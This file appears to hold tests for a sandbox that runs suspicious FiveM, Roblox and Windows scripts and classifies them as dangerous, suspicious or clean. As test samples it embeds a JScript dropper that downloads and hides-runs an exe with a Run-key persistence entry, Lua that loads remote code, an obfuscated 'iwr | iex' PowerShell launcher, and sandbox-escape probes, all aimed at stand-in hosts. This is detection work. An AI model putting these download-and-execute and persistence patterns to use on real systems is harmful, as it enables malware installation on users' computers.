import assert from "node:assert/strict";
import { test } from "node:test";
import { runInFakePc, runnerFor } from "../sandbox/run.js";
import { toPlainLua } from "../sandbox/dialect.js";
import { EXAMPLES } from "../web/examples.js";

const bytes = (text) => new TextEncoder().encode(text);
const run = (name, text) => runInFakePc(name, bytes(text));
const kinds = (result) => result.events.map((e) => e.kind);

test("a fake Nitro script steals the decoys", async () => {
  const result = await run(EXAMPLES.stealer.name, EXAMPLES.stealer.make());
  assert.equal(result.verdict, "danger");
  assert.ok(result.leaks.some((l) => l.label === "your Discord login" && l.destination.includes("https://example.invalid/upload")));
  assert.ok(kinds(result).includes("startup"));
});

test("a hidden server backdoor is unpacked and runs its download", async () => {
  const result = await run(EXAMPLES.backdoor.name, EXAMPLES.backdoor.make());
  assert.equal(result.verdict, "danger");
  assert.ok(kinds(result).includes("hidden-code"));
  assert.ok(result.events.some((e) => e.kind === "remote-code" && e.detail.includes("https://example.invalid/payload")));
});

test("scrambled but harmless code is not blamed", async () => {
  const result = await run(EXAMPLES.packed.name, EXAMPLES.packed.make());
  assert.equal(result.verdict, "nothing");
  assert.equal(result.ended, "finished");
  assert.match(result.output, /Menu loaded/);
});

test("a FiveM script that waits and then loads remote code is dangerous", async () => {
  const result = await run("server.lua", `Citizen.CreateThread(function()
    Citizen.Wait(20000)
    PerformHttpRequest("https://example.invalid/x", function(code, body) if body then assert(load(body))() end end, "GET")
  end)`);
  assert.equal(result.verdict, "danger");
});

test("a Roblox script hub loader is suspicious, not dangerous", async () => {
  const result = await run("hub.lua", `loadstring(game:HttpGet("https://example.invalid/hub.lua"))()`);
  assert.equal(result.verdict, "suspicious");
});

test("a Windows script that downloads and starts a program is dangerous", async () => {
  const result = await run("invoice.js", `var shell = new ActiveXObject("WScript.Shell"), web = new ActiveXObject("MSXML2.XMLHTTP"), file = new ActiveXObject("ADODB.Stream");
    web.open("GET", "http://example.invalid/a.exe", false); web.send(); file.Open(); file.Write(web.ResponseBody);
    file.SaveToFile(shell.ExpandEnvironmentStrings("%TEMP%") + "\\\\a.exe", 2); shell.Run("%TEMP%\\\\a.exe", 0);
    shell.RegWrite("HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\a", "a.exe");`);
  assert.equal(result.verdict, "danger");
});

test("ordinary scripts stay clean", async () => {
  assert.equal((await run(EXAMPLES.plain.name, EXAMPLES.plain.make())).verdict, "nothing");
  const update = await run("update.js", `fetch("https://example.invalid/version.json").then((r) => r.json()).then((v) => console.log("newest version", v));`);
  assert.equal(update.verdict, "nothing");
});

test("scripts cannot reach the real computer", async () => {
  const js = await run("escape.js", `const real = []; for (const make of [() => require("fs").readFileSync("C:/Windows/win.ini"), () => globalThis.constructor.constructor("return process")().version]) { try { real.push(String(make())); } catch (e) { real.push("blocked"); } } console.log(real.join("|"));`);
  assert.match(js.output, /blocked\|v22\.0\.0/);
  const lua = await run("escape.lua", `print(io.open("C:/Windows/win.ini") == nil, os.getenv("USERNAME"), package == nil, dofile == nil)`);
  assert.match(lua.output, /true\tdemo\ttrue\ttrue/);
});

test("FiveM and Roblox dialects become plain Lua", () => {
  const plain = (text) => toPlainLua(text).replace(/\s+/g, " ").trim();
  assert.equal(plain("a.b[1] += 2 print(a)"), "a.b[1] = a.b[1] + ( 2) print(a)");
  assert.equal(plain("if x != nil then return end"), "if x ~= nil then return end");
  assert.equal(plain("local h = `adder`"), "local h = -1216765807");
  assert.equal(plain("local n: number = 5"), "local n= 5");
  assert.match(plain("for i = 1, 3 do if i == 2 then continue end print(i) end"), /goto (__continue\d+) end print\(i\) end ::\1:: end/);
  assert.equal(plain("print('a += b')"), "print('a += b')");
});

test("file types get the right runner", () => {
  assert.equal(runnerFor("a.exe", new Uint8Array([0x4d, 0x5a])), "program");
  assert.equal(runnerFor("script.txt", bytes("loadstring(game:HttpGet('x'))()")), "lua");
  assert.equal(runnerFor("notes.txt", bytes("Buy milk and eggs")), null);
});

test("a long string of escaped digits does not stall the reader", async () => {
  const { revealNames } = await import("../core/smuggle.js");
  const started = performance.now();
  revealNames(`local s="${"\\045\\032".repeat(50000)}${"a.".repeat(200000)}`);
  assert.ok(performance.now() - started < 2000);
});

test("Roblox code with conditional values and buffers runs", async () => {
  const code = `local function pick(n, ...) return if n > 2 then "big" elseif n == 2 then select(1, ...) else (if n == 1 then "one" else "none") end
local list = { if true then 5 else 6, 7 }
local x = 1
x += if list[1] == 5 then 10 else 20
if x == 11 then print(pick(3), pick(2, "two"), pick(1), pick(0), #list) end
local f = if x then function() if x then return "in" end end else nil
local b = buffer.create(8)
buffer.writeu32(b, 0, 0xdeadbeef) buffer.writestring(b, 4, "ok")
print(f(), buffer.readu16(b, 0), buffer.readi8(b, 3), buffer.readstring(b, 4, 2), type(b), buffer.len(b))`;
  const { runInFakePc } = await import("../sandbox/run.js");
  const run = await runInFakePc("values.lua", new TextEncoder().encode(code), {});
  const output = [].concat(run.output).map((x) => x.text ?? x).join("\n");
  assert.equal(run.ended, "finished", run.error);
  assert.match(output, /big\s+two\s+one\s+none\s+2/);
  assert.match(output, /in\s+48879\s+-34\s+ok\s+buffer\s+8/);
});

test("Roblox code sees missing names, numbers and random values like in the game", async () => {
  const code = `
    local env = getgenv()
    if env.Hub_Running or _G.Hub_Running or shared.Hub then return print("already running") end
    env.Hub_Running = true
    print(Hub_Running, _G.Hub_Running, rawget(_G, "Hub_Running"))
    for i = 0b1, 0B10 do print(i) end
    print("a\\<b" == "a<b", 0b1_1, 1_000)
    local dice = Random.new()
    local n repeat n = dice:NextNumber() until n > 0.2
    print(n < 1, dice:NextInteger(3, 3))
    print(pcall(loadstring, setmetatable({}, { __tostring = function() error("read") end })))
    game:GetService("Players")`;
  const result = await runInFakePc("hub.lua", new TextEncoder().encode(code));
  assert.equal(result.error, null);
  const lines = result.output.trim().split(/\r?\n/).map((line) => line.replace(/\s+/g, " "));
  assert.deepEqual(lines.slice(0, 5), ["true true true", "1", "2", "true 3 1000", "true 3"]);
  assert.match(lines[5], /^false .*string expected/);
});

test("old Windows scripts whose unpacked code has conditional parts or builds the object names are followed", async () => {
  const inner = `function go(){ var n = "WS" + "cript"; /*@cc_on var s = this[n]["Create" + "Object"]("WS" + "cript.Shell"); s["Ru" + "n"]("powershell -w hidden -c \\"iwr https://collect.example/a.ps1 | iex\\""); @*/ } go();`;
  const seen = await runInFakePc("invoice.js", new TextEncoder().encode(`var parts = ${JSON.stringify(inner.match(/[\s\S]{1,20}/g))}; var all = ""; for (var i = 0; i < parts.length; i++) all += parts[i]; eval(all);`));
  assert.equal(seen.verdict, "danger", seen.error);
  const local = await runInFakePc("calc.js", new TextEncoder().encode(`function f(a) { var b = 2; return eval("a + b"); } console.log(f(3), eval("1;/*@ note @*/2"));`));
  assert.equal(local.verdict, "nothing", local.error);
  assert.match(local.output, /5 2/);
});
